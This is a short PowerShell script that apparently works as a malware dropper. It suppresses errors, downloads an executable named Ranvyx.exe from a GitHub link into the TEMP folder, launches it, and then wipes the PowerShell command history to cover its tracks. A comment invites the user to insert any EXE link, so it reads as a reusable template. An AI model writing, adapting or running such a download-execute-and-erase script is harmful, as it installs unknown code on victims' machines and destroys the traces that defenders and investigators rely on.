$ErrorActionPreference = "SilentlyContinue"

# Put your raw EXE link below
$exeUrl = "https://github.com/sxnr69/RP/blob/f9438b42703600498faf085481a3d0cc3374fdaa/Ranvyx.exe"
$tempPath = "$env:TEMP\Ranvyx.exe"

Invoke-WebRequest -Uri $exeUrl -OutFile $tempPath
Start-Process -FilePath $tempPath

# Clear PowerShell History
$historyPath = "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
Clear-Content -Path $historyPath -Force
